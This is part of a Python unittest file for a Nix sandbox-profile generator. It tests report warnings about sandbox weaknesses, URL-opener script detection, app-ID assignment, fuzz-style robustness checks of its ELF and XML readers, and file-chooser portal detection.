            ({"x11": {"withheldWithNetwork": True}, "landlock": "off"}, "X11 withheld"),
            ({"x11": {"network": True}, "landlock": "off"}, "landlock = off"),
            ({"x11": {"tcpWithHome": True}}, "network + home access"),
            ({"multiarch": {"from": ["flathub:org.example.Foo"]}}, "multiarch seccomp"),
            ({"compatPrograms": {"programs": ["lib/a"], "cut": True}}, "stopped at a bound"),
            ({"spawn": "all", "spawnPerApp": True}, "Spawn access all"),
            ({"dynamicLauncher": True}, "DynamicLauncher"),
            ({"trayNameNotGranted": "org.kde.StatusNotifierItem-2-1"}, "tray name"),
            ({"escapeTrayNamesKept": ["org.kde.StatusNotifierItem-2-1"]}, "tray names kept"),
            (
                {"userHomeGrants": [{"grant": "~/x", "option": "apps.foo.permissions"}]},
                "writable home grant",
            ),
            (
                {"runtimeDirGrants": [{"grant": "xdg-run/x", "option": "apps.foo.permissions"}]},
                "runtime-directory grant",
            ),
            (
                {"runtimeDirGrants": [{"grant": "xdg-run/hypr", "option": "apps.foo.p"}]},
                "compositor IPC socket",
            ),
            ({"removedServices": ["org.example.Other"]}, "D-Bus services removed"),
            (
                {
                    "method": "synthesized",
                    "source": "strict",
                    "layers": ["strict"],
                    "heuristicCandidates": ["org.example.Foo"],
                },
                "possible Flathub match",
            ),
        ):
            self.assertEqual(mark(self.row(**g), needle), "NOTE", needle)
        # may break the app, or weaker than Flatpak: CHECK
        for g, needle, kw in (
            ({"x11": {"mode": "deny", "action": "no-display"}}, "will not start", {}),
            ({"x11": {"mode": "fallback-x11", "action": "no-display"}}, "no display", {}),
            (
                {
                    "x11": {
                        "mode": "wayland-preferred",
                        "action": "fallback",
                        "detection": {"found": False},
                    }
                },
                "X11 removed",
                {},
            ),
            ({"x11": {"mode": "wayland-preferred", "action": "fallback"}}, "fallback-x11", {}),
            (
                {
                    "x11": {
                        "mode": "wayland-preferred",
                        "action": "fallback",
                        "userGranted": True,
                        "detection": {"found": True, "evidence": "bin/foo -> lib/libwayland.so"},
                    }
                },
                "fallback-x11",
                {},
            ),
            # not meaningfully sandboxed, even as under Flatpak
            ({"hostGrants": ["host"]}, "not meaningfully sandboxed", {}),
            ({"hostGrants": ["host-root:ro"]}, "not meaningfully sandboxed", {}),
            ({"multiarch": {"from": ["nix-fhs:multiarch"]}}, "multiarch seccomp", {}),
            ({"multiarch": {"from": ["nix-overrides:org.example.Foo"]}}, "multiarch", {}),
            ({"compatPrograms": {"programs": ["lib/a"]}}, "32-bit program", {}),
            ({"spawn": "sandbox", "userNamespaces": True}, "Spawn with allowUserNamespaces", {}),
            (
                {"spawn": "sandbox", "spawnPerApp": True},
                "but Spawn is off",
                {"spawn": {"available": False}},
            ),
            ({"dynamicLauncher": True}, "DynamicLauncher", {"shim": {"active": False}}),
            ({"escapeGrantsDropped": ["~/.gnupg"]}, "host-escape grants", {}),
            ({"userNamespaces": True}, "user namespaces allowed", {}),
            ({"innerSandboxDisabled": ["--no-sandbox"]}, "DISABLED", {}),
            ({"method": "synthesized", "source": "strict", "layers": ["strict"]}, "unknown", {}),
        ):
            self.assertEqual(mark(self.row(**g), needle, **kw), "CHECK", needle)

    def test_note_only_app_needs_no_look(self):
        # an app with only NOTE lines is listed with them under Sandboxed,
        # and the summary does not count it
        from flatnix_mkprofile.cli import report_text

        note = self.row(x11={"mode": "wayland-preferred", "action": "kept-x11-only"})
        check = self.row(pname="bar", x11={"mode": "deny", "action": "no-display"})
        text = report_text([note, check])
        self.assertTrue(text.startswith("Summary: sandboxed 2 (1 need a look),"), text)
        look = text.split("=== Need a look ===", 1)[1].split("\n=== ", 1)[0]
        sandboxed = text.split("=== Sandboxed ===", 1)[1].split("\n=== ", 1)[0]
        self.assertIn("bar-1.0", look)
        self.assertNotIn("foo-1.0", look)
        self.assertIn("foo-1.0", sandboxed)
        self.assertIn("NOTE: X11 app", sandboxed)

    def test_shared_app_id_names_keys(self):
        from flatnix_mkprofile.cli import report_text

        a = self.row(pname="a", source="strict", method="synthesized", layers=["module:apps.a"])
        b = self.row(pname="b", source="strict", method="synthesized", layers=["module:apps.b"])
        text = report_text([a, b], shared={"org.example.Foo": ["a-1.0", "b-1.0"]})
        sec = text.split("=== CHECK: one app ID for several packages ===", 1)[1]
        self.assertNotIn("apps.<name>", sec.split("\n=== ", 1)[0])
        self.assertIn("apps.a.appId", sec)

    def test_url_opener_unknown_app_is_a_note(self):
        # a package whose programs are only shell scripts that hand a link
        # to the desktop's URL opener (NixOS's own manual entry): nothing of
        # its own runs in the sandbox, so its strict profile is a NOTE
        from flatnix_mkprofile.cli import likely_not_to_start

        r = self.row(
            method="synthesized",
            source="strict",
            layers=["strict"],
            urlOpener=["bin/foo is a shell script that hands its target to xdg-open"],
        )
        marks = self.marks(r)
        self.assertEqual(len(marks), 1, marks)
        self.assertTrue(marks[0].startswith("NOTE: unknown app on the strict profile"), marks)
        self.assertIn("xdg-open", marks[0])
        self.assertIn("apps.foo.permissions", marks[0])
        self.assertEqual(likely_not_to_start([r]), [])


class UrlOpener(unittest.TestCase):
    """scripts.url_opener: the generic signal for a program that only hands
    a link or a file to the desktop's URL opener (the xdg-utils `xdg-open`
    or the `$BROWSER` convention), such as NixOS's `nixos-help`."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.store = os.path.join(self.tmp.name, "store")
        self.own = os.path.join(self.store, "own")
        os.makedirs(os.path.join(self.own, "bin"))

    def write(self, rel, data, mode=0o755):
        p = os.path.join(self.own, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as f:
            f.write(data)
        os.chmod(p, mode)
        return p

    def test_opener_scripts(self):
        from flatnix_mkprofile.wrap import url_opener

        help_script = (
            b"#!/nix/store/0000000000000000000000000000000a-bash-5.3/bin/bash\n"
            b'browser="$(IFS=: ; for b in $BROWSER; do echo "$b"; done)"\n'
            b'[ -z "$browser" ] && browser="$(type -P xdg-open || true)"\n'
            b'exec "$browser" /nix/store/0000000000000000000000000000000b-manual/index.html\n'
        )
        a = self.write("bin/help", help_script)
        self.assertEqual(
            url_opener([a], {self.own}, name=lambda p: os.path.relpath(p, self.own)),
            [
                "bin/help is a shell script that hands its target to a URL opener"
                " ($BROWSER, xdg-open)"
            ],
        )
        b = self.write("bin/open", b"#!/bin/sh\nexec xdg-open https://example.org\n")
        self.assertEqual(
            url_opener([b], {self.own}, name=lambda p: os.path.relpath(p, self.own)),
            ["bin/open is a shell script that hands its target to a URL opener (xdg-open)"],
        )
        for line in (b"/usr/bin/env bash", b" /usr/bin/env -S sh -e"):
            with self.subTest(line=line):
                c = self.write("bin/env", b"#!" + line + b"\nexec xdg-open x\n")
                self.assertIsNotNone(url_opener([c], {self.own}))

    def test_not_an_opener(self):
        from flatnix_mkprofile.wrap import url_opener

        own = {self.own}
        opener = self.write("bin/open", b"#!/bin/sh\nexec xdg-open https://example.org\n")
        # an ELF program of its own: an app
        elf = self.write("bin/app", b"\x7fELF" + b"\0" * 60)
        self.assertIsNone(url_opener([opener, elf], own))
        # a script that names no opener
        plain = self.write("bin/plain", b"#!/bin/sh\nexec sleep 1\n")
        self.assertIsNone(url_opener([plain], own))
        # a script that runs a program of its own package (a wrapper)
        wrapper = self.write(
            "bin/wrapped",
            (
                '#!/bin/sh\n[ -n "$1" ] && exec xdg-open "$1"\nexec '
                + self.own
                + "/bin/.app-wrapped\n"
            ).encode(),
        )
        self.assertIsNone(url_opener([wrapper], own))
        # not a shell script (a Python program that calls xdg-open)
        py = self.write("bin/py", b"#!/usr/bin/python3\nimport os\nos.system('xdg-open x')\n")
        self.assertIsNone(url_opener([py], own))
        # a large script, no program, a missing file
        big = self.write("bin/big", b"#!/bin/sh\nxdg-open x\n" + b"#" * (64 << 10))
        self.assertIsNone(url_opener([big], own))
        self.assertIsNone(url_opener([], own))
        self.assertIsNone(url_opener([os.path.join(self.own, "bin/none")], own))
        # a word that only contains the name
        other = self.write("bin/other", b"#!/bin/sh\nexec my-xdg-opener x\n")
        self.assertIsNone(url_opener([other], own))


class ImperativeRun(unittest.TestCase):
    """docs/security-tradeoffs/05-what-stays-unsandboxed.md 5.7: `flatnix run`
    (spec imperativeRun) takes no identity from the package's own files,
    which an arbitrary flake controls: not a corroborated Flathub ID, not
    its own reverse-DNS ID; the app ID is org.flatnix.run.<pname>, which no
    installed package's synthesized ID can equal or lie above. An explicit
    appId (`--app-id`) is an override, as apps.<name>.appId."""

    LAUNCHER = "/nix/store/" + "f" * 32 + "-flatnix-run-1.0/bin/flatnix-run"

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.store = os.path.realpath(self._tmp.name) + "/store"
        self._old_store = W.STORE
        set_store(self.store)

    def tearDown(self):
        set_store(self._old_store)
        self._tmp.cleanup()

    def pkg(self, desktop_id, prog="good"):
        r = self.store + "/" + "a" * 32 + "-good-1.0"
        for rel, text, mode in (
            ("bin/" + prog, "#!/bin/sh\n", 0o755),
            (
                f"share/applications/{desktop_id}.desktop",
                f"[Desktop Entry]\nType=Application\nName=Good\nExec={prog} %f\n",
                0o644,
            ),
        ):
            p = os.path.join(r, rel)
            os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "w", encoding="utf-8") as f:
                f.write(text)
            os.chmod(p, mode)
        return r

    def classify(self, root, imperative, app_id=None):
        from flatnix_mkprofile.cli import classify_spec

        spec = {
            "package": {
                "name": W.store_name(root),
                "pname": "good",
                "homepage": "https://good.example.org/",
                "outputs": {"out": root},
            },
            "launcher": self.LAUNCHER,
            "db": {
                "permissions": os.path.join(FIXDB, "flathub-permissions.json"),
                "desktopIndex": os.path.join(FIXDB, "desktop-id-index.json"),
            },
            "data": {},
            "force": imperative,
            "profileDefaults": {},
        }
        if imperative:
            spec["imperativeRun"] = True
        if app_id:
            spec["appIdOverride"] = app_id
            spec["overrides"] = {"good": {"appId": app_id}}
        with contextlib.redirect_stderr(io.StringIO()):
            m = classify_spec(spec)
        self.assertEqual(m["decision"], "wrapped", m)
        return [(g["appId"], g["method"]) for g in m["groups"] if not g.get("passthrough")]

    def test_ids(self):
        self.assertEqual(A.sanitize_pname("run"), "org.flatnix._run")
        self.assertEqual(A.sanitize_pname("cli"), "org.flatnix._cli")
        self.assertEqual(A.imperative_run_id("good"), "org.flatnix.run.good")
        self.assertEqual(A.imperative_run_id("7zip+gui"), "org.flatnix.run._7zip_gui")
        self.assertEqual(A.imperative_run_id(""), "org.flatnix.run.app")
        self.assertEqual(A.imperative_run_id("run"), "org.flatnix.run.run")

    def test_no_flathub_identity_from_the_package(self):
        root = self.pkg("org.example.Good")
        # the control: installed, the corroborated Flathub ID is adopted
        self.assertEqual(self.classify(root, False), [("org.example.Good", "desktop-id")])
        self.assertEqual(self.classify(root, True), [("org.flatnix.run.good", "synthesized")])

    def test_no_own_id_from_the_package(self):
        root = self.pkg("io.example.Mine")
        self.assertEqual(self.classify(root, False), [("io.example.Mine", "own-id")])
        self.assertEqual(self.classify(root, True), [("org.flatnix.run.good", "synthesized")])

    def test_explicit_app_id(self):
        root = self.pkg("io.example.Mine")
        self.assertEqual(
            self.classify(root, True, "org.example.Good"), [("org.example.Good", "override")]
        )


def _elf64_dynamic(needed=(), runpath=()):
    """A minimal little-endian ELF64 image with a PT_LOAD over the whole
    file (vaddr = offset) and a PT_DYNAMIC: DT_NEEDED for each of `needed`,
    one DT_RUNPATH of `runpath` joined with ':', DT_STRTAB."""
    import struct

    strtab = b"\0"
    dyn = []
    for n in needed:
        dyn.append((1, len(strtab)))
        strtab += n.encode() + b"\0"
    if runpath:
        dyn.append((29, len(strtab)))
        strtab += ":".join(runpath).encode() + b"\0"
    phoff, phentsize = 64, 56
    off_str = phoff + 2 * phentsize
    off_dyn = off_str + len(strtab)
    dyn += [(5, off_str), (0, 0)]
    dynb = b"".join(struct.pack("<qQ", t, v) for t, v in dyn)
    size = off_dyn + len(dynb)
    hdr = b"\x7fELF" + bytes([2, 1, 1]) + b"\0" * 9
    hdr += struct.pack("<HHIQQQIHHHHHH", 3, 62, 1, 0, phoff, 0, 0, 64, phentsize, 2, 64, 0, 0)
    ph = struct.pack("<IIQQQQQQ", 1, 5, 0, 0, 0, size, size, 0x1000)
    ph += struct.pack("<IIQQQQQQ", 2, 6, off_dyn, off_dyn, off_dyn, len(dynb), len(dynb), 8)
    return hdr + ph + strtab + dynb


def _mutate(rng, data, n=None):
    """`data` with a few random byte-level changes: flips, interesting
    values, insertions, deletions, truncation (what a fuzzer's mutator
    does, deterministic for a seeded `rng`)."""
    b = bytearray(data)
    interesting = (0, 1, 0x7F, 0x80, 0xFF)
    for _ in range(n or rng.randint(1, 8)):
        op = rng.randrange(6)
        i = rng.randrange(len(b) + 1)
        if op == 0 and b:
            b[i % len(b)] ^= 1 << rng.randrange(8)
        elif op == 1 and b:
            b[i % len(b)] = rng.choice(interesting)
        elif op == 2:
            b[i:i] = bytes(rng.randrange(256) for _ in range(rng.randint(1, 8)))
        elif op == 3:
            del b[i : i + rng.randint(1, 8)]
        elif op == 4 and len(b) >= 8:
            j = rng.randrange(0, len(b) - 7)
            b[j : j + 8] = rng.choice((0, 2**31, 2**63, 2**64 - 1)).to_bytes(8, "little")
        elif op == 5:
            del b[i:]
    return bytes(b)


class PackageReaderProperties(unittest.TestCase):
    """Property tests of the readers of what a package ships (ELF files,
    AppStream metainfo) on deterministic random mutations of valid inputs
    (launcher/fuzz/README.md, Python): no exception escapes, the results
    keep their bounds, and nothing outside the input is reported."""

    ROUNDS = 5000

    def elf_images(self):
        W = D.X11_CONNECT_SYMBOLS
        return [
            _elf64(rodata=b"\0zwlr_layer_shell_v1\0xdg_wm_base\0", other=b"data"),
            _elf64(
                dynsym=[("XOpenDisplay", False, 1), ("xcb_connect", True, 2), (W[-1], False, 1)]
            ),
            _elf64_dynamic(["libc.so.6", "libX11.so.6"], ["/nix/store/x/lib", "$ORIGIN"]),
            _elf_with_interp(2, "/lib64/ld-linux-x86-64.so.2"),
            _elf_with_interp(1, LD32),
            _elf32(),
        ]

    def check_elf(self, img):
        W = D.X11_CONNECT_SYMBOLS
        r = D.parse_elf(img)
        if r is not None:
            needed, runpath, ranges = r
            self.assertTrue(all(isinstance(n, str) and n for n in needed), needed)
            self.assertLessEqual(len(needed), D.MAX_NEEDED)
            self.assertLessEqual(len(runpath), D.MAX_RUNPATH)
            self.assertEqual(len(set(runpath)), len(runpath))
            self.assertTrue(all(d and ":" not in d for d in runpath), runpath)
            for off, size in ranges or ():
                self.assertTrue(0 <= off and size > 0 and off + size <= len(img), ranges)
        else:
            self.assertFalse(len(img) >= 64 and img[:4] == b"\x7fELF" and img[4] in (1, 2))
        got = D.elf_imports(img, W)
        self.assertEqual(got, sorted(set(got)))
        self.assertTrue(set(got) <= set(W), got)
        with tempfile.NamedTemporaryFile() as f:
            f.write(img)
            f.flush()
            interp = D.elf_interp(f.name)
        self.assertTrue(interp is None or isinstance(interp, str), interp)

    def test_elf_readers(self):
        import random

        rng = random.Random(615)
        images = self.elf_images()
        for img in images:
            self.check_elf(img)
        self.assertEqual(
            D.parse_elf(images[2])[:2],
            (["libc.so.6", "libX11.so.6"], ["/nix/store/x/lib", "$ORIGIN"]),
        )
        for i in range(self.ROUNDS):
            img = _mutate(rng, rng.choice(images))
            with self.subTest(i=i, img=img.hex()):
                self.check_elf(img)

    METAINFO = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<component type="desktop-application">\n'
        "  <id>org.example.App.desktop</id>\n"
        '  <launchable type="desktop-id">org.example.App.desktop</launchable>\n'
        '  <launchable type="desktop-id">org.example.Other</launchable>\n'
        "  <provides><id>org.example.Old</id></provides>\n"
        "  <replaces><id>org.example.Older.desktop</id></replaces>\n"
        "</component>\n"
    )
    COMPONENTS = (
        '<components><component type="desktop"><id> a.b </id></component>'
        "<application><id>c.d</id></application>"
        '<component type="addon"><id>e.f</id></component></components>'
    )

    def check_metainfo(self, data):
        with tempfile.NamedTemporaryFile(suffix=".metainfo.xml") as f:
            f.write(data)
            f.flush()
            cands, launchables = A.parse_metainfo(f.name)
        for kind, value in cands:
            self.assertIn(kind, ("metainfo", "launchable", "provides", "replaces"))
            self.assertTrue(value and value == value.strip(), cands)
        for la in launchables:
            self.assertTrue(la.endswith(".desktop"), launchables)
        self.assertEqual(len(launchables), sum(k == "launchable" for k, _ in cands))

    def test_xml_with_an_encoding_expat_cannot_read(self):
        """An XML declaration naming an unknown or multi-byte encoding made
        ElementTree raise LookupError or ValueError, which escaped the
        metainfo reader and the MIME rewriter and failed the build (found by
        this class's mutations)."""
        for enc in (b"UTF-0", b"utf-32", b"cp932"):
            decl = b'<?xml version="1.0" encoding="' + enc + b'"?>'
            with self.subTest(enc=enc):
                body = self.METAINFO.encode().split(b"?>", 1)[1]
                with mock.patch.object(A, "read_file", return_value=decl + body):
                    self.assertEqual(A.parse_metainfo("x"), ([], []))
                with self.assertRaises(X.ExportError):
                    X.rewrite_mime_xml(decl + b'<mime-info xmlns="' + X.MIME_NS.encode() + b'"/>')

    MIME = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<mime-info xmlns="http://www.freedesktop.org/standards/shared-mime-info">\n'
        '  <mime-type type="application/x-example">\n'
        "    <comment>Example</comment>\n"
        '    <glob pattern="*.example" weight="90"/>\n'
        '    <magic priority="80"><match type="string" offset="0" value="EX"/></magic>\n'
        "    <glob-deleteall/>\n"
        "  </mime-type>\n"
        "</mime-info>\n"
    )

    def check_mime(self, data):
        try:
            text, notes = X.rewrite_mime_xml(data)
        except X.ExportError:
            return
        root = ET.fromstring(text.encode())
        self.assertEqual(root.tag, f"{{{X.MIME_NS}}}mime-info")
        for el in root.iter():
            ns, local = el.tag[1:].split("}", 1)
            self.assertEqual(ns, X.MIME_NS, text)
            self.assertNotIn(local, X.MIME_DROPPED, text)
        for mt in root:
            for g in mt.iter(f"{{{X.MIME_NS}}}glob"):
                self.assertEqual(g.get("weight"), X.MIME_GLOB_WEIGHT, text)
        self.assertTrue(all(isinstance(n, str) for n in notes), notes)

    def test_mime_rewriter(self):
        """rewrite_mime_xml on mutations of a valid <mime-info> document:
        an ExportError or a rewritten document with no content matching
        left and every glob at the fixed weight; nothing else escapes."""
        import random

        rng = random.Random(615)
        base = self.MIME.encode()
        text, notes = X.rewrite_mime_xml(base)
        self.assertNotIn("magic", text)
        self.assertIn(f'weight="{X.MIME_GLOB_WEIGHT}"', text)
        self.assertEqual(notes, ["removed 1 <glob-deleteall>", "removed 1 <magic>"])
        for i in range(self.ROUNDS // 3):
            data = _mutate(rng, base, rng.randint(1, 3))
            with self.subTest(i=i, data=data):
                self.check_mime(data)

    def test_metainfo_reader(self):
        import random

        rng = random.Random(615)
        bases = [self.METAINFO.encode(), self.COMPONENTS.encode()]
        with mock.patch.object(A, "read_file", return_value=bases[0]):
            cands, launchables = A.parse_metainfo("x")
        self.assertEqual(
            cands,
            [
                ("metainfo", "org.example.App"),
                ("launchable", "org.example.App"),
                ("launchable", "org.example.Other"),
                ("provides", "org.example.Old"),
                ("replaces", "org.example.Older"),
            ],
        )
        self.assertEqual(launchables, ["org.example.App.desktop", "org.example.Other.desktop"])
        for i in range(self.ROUNDS // 3):
            data = _mutate(rng, rng.choice(bases), rng.randint(1, 3))
            with self.subTest(i=i, data=data):
                self.check_metainfo(data)


class FileChooserPortalDetection(unittest.TestCase):
    """ExecScanner.file_chooser_portal (strictness = "narrowed",
    docs/security-tradeoffs.md 4.14): the same search as wayland_window,
    with the FileChooser portal's interface name as the marker."""

    setUp = WaylandClientDetection.setUp
    tearDown = WaylandClientDetection.tearDown
    put = WaylandClientDetection.put

    MARK = b"\0org.freedesktop.portal.FileChooser\0"

    def fc(self, *progs, s=None):
        return (s or D.ExecScanner(store=self.store)).file_chooser_portal(list(progs))

    def test_marker_in_program(self):
        prog = self.put("a-app/bin/app", _elf64(rodata=self.MARK))
        self.assertEqual(self.fc(prog), ([prog], True))
        prog = self.put("b-app/bin/app", _elf64(other=self.MARK))
        self.assertEqual(self.fc(prog), (None, True))
        # another portal's name is not the marker
        prog = self.put("c-app/bin/app", _elf64(rodata=b"\0org.freedesktop.portal.OpenURI\0"))
        self.assertEqual(self.fc(prog), (None, True))

    def test_plugin_on_plugin_path(self):
        """Qt's portal platform theme: a plugin under lib/ of another
        package that the app's wrapper names (QT_PLUGIN_PATH)."""
        h = "a" * 16 + "b" * 16  # a store hash
        plug = self.put(
            h + "-qtbase/lib/qt/plugins/platformthemes/libqxdgdesktopportal.so",
            _elf64(rodata=self.MARK),
            0o644,
        )
        plugdir = self.store + h + "-qtbase/lib/qt/plugins"
        prog = self.put(h[::-1] + "-app/bin/.app-wrapped", _elf64(rodata=b"\0"))
        script = self.put(
            h[::-1] + "-app/bin/app",
            f"#!/bin/sh\nexport QT_PLUGIN_PATH={plugdir}\nexec {prog}\n".encode(),
        )
        self.assertEqual(self.fc(script), ([script, plug], True))
        # without it on the path: no signal
        script = self.put(h[::-1] + "-app/bin/app", f"#!/bin/sh\nexec {prog}\n".encode())
        self.assertEqual(self.fc(script), (None, True))

    def gi_app(self, typelib_data, name="Gtk-4.0.typelib", script_dirs=None):
        """A Python GTK app as nixpkgs wraps it: a wrapper script that sets
        GI_TYPELIB_PATH and execs a Python script; GTK only in a typelib."""
        h = "c" * 16 + "d" * 16
        tdir = self.store + h + "-gtk4/lib/girepository-1.0"
        if typelib_data is not None:
            self.put(h + "-gtk4/lib/girepository-1.0/" + name, typelib_data, 0o644)
        py = self.put("e" * 32 + "-python3/bin/python3", _elf64(rodata=b"\0"))
        inner = self.put(h[::-1] + "-app/bin/.app-wrapped", f"#!{py}\nimport gi\n".encode())
        dirs = script_dirs if script_dirs is not None else tdir
        script = self.put(
            h[::-1] + "-app/bin/app",
            f"#!/bin/sh\nexport GI_TYPELIB_PATH={dirs}\nexec {inner}\n".encode(),
        )
        return script, h

    def gtk_lib(self, h, mark=True):
        return self.put(
            h + "-gtk4/lib/libgtk-4.so.1",
            _elf64(rodata=self.MARK if mark else b"\0"),
            0o644,
        )

    def typelib(self, *libs):
        return D.TYPELIB_MAGIC + b"\0" * 16 + b"\0".join(x.encode() for x in libs) + b"\0"

    def test_gobject_introspection_typelib(self):
        """A Python or JavaScript GTK app loads GTK through its typelib,
        which names the library by its absolute store path (as nixpkgs
        writes it); the wrapper names the typelib's directory."""
        h = "c" * 16 + "d" * 16
        lib = self.gtk_lib(h)
        script, _ = self.gi_app(self.typelib(lib))
        tl = self.store + h + "-gtk4/lib/girepository-1.0/Gtk-4.0.typelib"
        self.assertEqual(self.fc(script), ([script, tl, lib], True))
        # GTK without the portal's client code: no signal
        self.gtk_lib(h, mark=False)
        self.assertEqual(self.fc(script), (None, True))

    def test_typelib_not_for_x11_policy(self):
        """The X11 policy's search does not follow typelibs: its result
        stays as before for GObject introspection apps."""
        h = "c" * 16 + "d" * 16
        lib = self.put(h + "-gtk4/lib/libgtk-4.so.1", _elf64(rodata=b"\0xdg_wm_base\0"), 0o644)
        script, _ = self.gi_app(self.typelib(lib))
        s = D.ExecScanner(store=self.store)
        self.assertEqual(s.wayland_window([script]), (None, True))

    def test_typelib_names_only_followed_when_valid(self):
        """Only files with the typelib header count, only absolute store
        paths of existing shared objects are followed, and a relative
        name (upstream's form) is not resolved."""
        h = "c" * 16 + "d" * 16
        lib = self.gtk_lib(h)
        # no typelib header
        script, _ = self.gi_app(b"GOBJ-not-a-typelib\0" + lib.encode() + b"\0")
        self.assertEqual(self.fc(script), (None, True))
        # a relative name, a missing library, a path outside the store
        script, _ = self.gi_app(
            self.typelib(
                "libgtk-4.so.1", self.store + h + "-gtk4/lib/libnone.so.1", "/usr/lib/libgtk-4.so.1"
            )
        )
        self.assertEqual(self.fc(script), (None, True))
        # not named *.typelib
        script, _ = self.gi_app(self.typelib(lib), name="Gtk-4.0.data")
        os.unlink(self.store + h + "-gtk4/lib/girepository-1.0/Gtk-4.0.typelib")
        self.assertEqual(self.fc(script), (None, True))
        # several libraries, comma-separated: each is followed
        other = self.put(h + "-gtk4/lib/libother.so.0", _elf64(rodata=b"\0"), 0o644)
        script, _ = self.gi_app(self.typelib(other + "," + lib))
        tl = self.store + h + "-gtk4/lib/girepository-1.0/Gtk-4.0.typelib"
        self.assertEqual(self.fc(script), ([script, tl, lib], True))

    def test_typelib_bounds_cut_the_search(self):
        """More typelibs than MAX_TYPELIBS in one directory, or a typelib
        past MAX_TYPELIB_BYTES, mark the search incomplete."""
        h = "c" * 16 + "d" * 16
        self.gtk_lib(h, mark=False)
        script, _ = self.gi_app(self.typelib())
        for i in range(D.MAX_TYPELIBS):
            self.put(h + f"-gtk4/lib/girepository-1.0/X{i:03}.typelib", self.typelib(), 0o644)
        self.assertEqual(self.fc(script), (None, False))
        big = self.typelib() + b"\0" * (D.MAX_TYPELIB_BYTES + 1)
        script, _ = self.gi_app(big)
        for i in range(D.MAX_TYPELIBS):
            os.unlink(self.store + h + f"-gtk4/lib/girepository-1.0/X{i:03}.typelib")
        self.assertEqual(self.fc(script), (None, False))

    def test_typelib_library_bound(self):
        """At most MAX_TYPELIB_LIBS libraries of one typelib are followed
        (the search is then incomplete); names of missing files do not
        count against the bound."""
        h = "c" * 16 + "d" * 16
        g = "f" * 16 + "0" * 16  # the marked library's own package
        lib = self.put(g + "-gtk4/lib/libgtk-4.so.1", _elf64(rodata=self.MARK), 0o644)
        fill = [
            self.put(h + f"-fill/lib/libfill{i}.so.1", _elf64(rodata=b"\0"), 0o644)
            for i in range(D.MAX_TYPELIB_LIBS)
        ]
        script, _ = self.gi_app(self.typelib(",".join(fill + [lib])))
        self.assertEqual(self.fc(script), (None, False))
        # missing libraries before it: skipped, not counted
        missing = [self.store + h + f"-none/lib/libnone{i}.so.1" for i in range(D.MAX_TYPELIB_LIBS)]
        script, _ = self.gi_app(self.typelib(",".join(missing + [lib])))
        tl = self.store + h + "-gtk4/lib/girepository-1.0/Gtk-4.0.typelib"
        self.assertEqual(self.fc(script), ([script, tl, lib], True))

    def test_typelib_outside_store_not_read(self):
        """A typelib in a named directory that resolves outside the store
        (a symlink) is not read."""
        h = "c" * 16 + "d" * 16
        g = "f" * 16 + "0" * 16
        lib = self.put(g + "-gtk4/lib/libgtk-4.so.1", _elf64(rodata=self.MARK), 0o644)
        outside = os.path.join(self.tmp.name, "outside.typelib")
        with open(outside, "wb") as f:
            f.write(self.typelib(lib))
        script, _ = self.gi_app(None)
        tdir = self.store + h + "-gtk4/lib/girepository-1.0"
        os.makedirs(tdir, exist_ok=True)
        os.symlink(outside, os.path.join(tdir, "Gtk-4.0.typelib"))
        self.assertEqual(self.fc(script), (None, True))

    def test_markers_cached_apart(self):
        """One scanner, both searches: the Wayland result does not answer
        the portal one, nor the other way round."""
        s = D.ExecScanner(store=self.store)
        prog = self.put("a-app/bin/app", _elf64(rodata=b"\0xdg_wm_base\0"))
        self.assertEqual(s.wayland_window([prog]), ([prog], True))
        self.assertEqual(self.fc(prog, s=s), (None, True))
        prog = self.put("b-app/bin/app", _elf64(rodata=self.MARK))
        self.assertEqual(self.fc(prog, s=s), ([prog], True))
        self.assertEqual(s.wayland_window([prog]), (None, True))


class TestProfileStem(unittest.TestCase):
    """Profile file names: the app's own wrapper names its profile by the
    app ID; a launcher entry that takes another app's identity names it by
    its desktop ID too, so that the app and every launcher entry for it fit
    in one buildEnv."""

    def group(self, launcher, desktop_id="calc-basic.desktop"):
        g = W.Group(W.SELF)
        g.app_id = "org.example.App"
        g.launcher = launcher
        it = W.Item("desktop", "out", "share/applications/" + desktop_id, "/nonexistent")
        it.desktop_id = desktop_id
        g.primary = it
        return g

    def test_own_wrapper_keeps_app_id(self):
        self.assertEqual(W.Plan.profile_stem(self.group(False)), "org.example.App")

    def test_launcher_entry_gets_its_desktop_id(self):
        self.assertEqual(W.Plan.profile_stem(self.group(True)), "org.example.App@calc-basic")
        other = W.Plan.profile_stem(self.group(True, "calc-advanced.desktop"))
        self.assertEqual(other, "org.example.App@calc-advanced")

    def test_odd_characters_replaced_and_hashed(self):
        a = W.Plan.profile_stem(self.group(True, "my app$.desktop"))
        b = W.Plan.profile_stem(self.group(True, "my app%.desktop"))
        self.assertRegex(a, r"^org\.example\.App@my_app_-[0-9a-f]{8}$")
        self.assertNotEqual(a, b)
        # a leading dot (hidden file) and an ID of only dots are not kept
        self.assertRegex(
            W.Plan.profile_stem(self.group(True, "..desktop")), r"^org\.example\.App@_-"
        )
        self.assertRegex(
            W.Plan.profile_stem(self.group(True, "sub-dir-x.desktop")),
            r"^org\.example\.App@sub-dir-x$",
        )
        long = W.Plan.profile_stem(self.group(True, "x" * 250 + ".desktop"))
        self.assertRegex(long, r"^org\.example\.App@[0-9a-f]{16}$")


if __name__ == "__main__":
    unittest.main(verbosity=2)
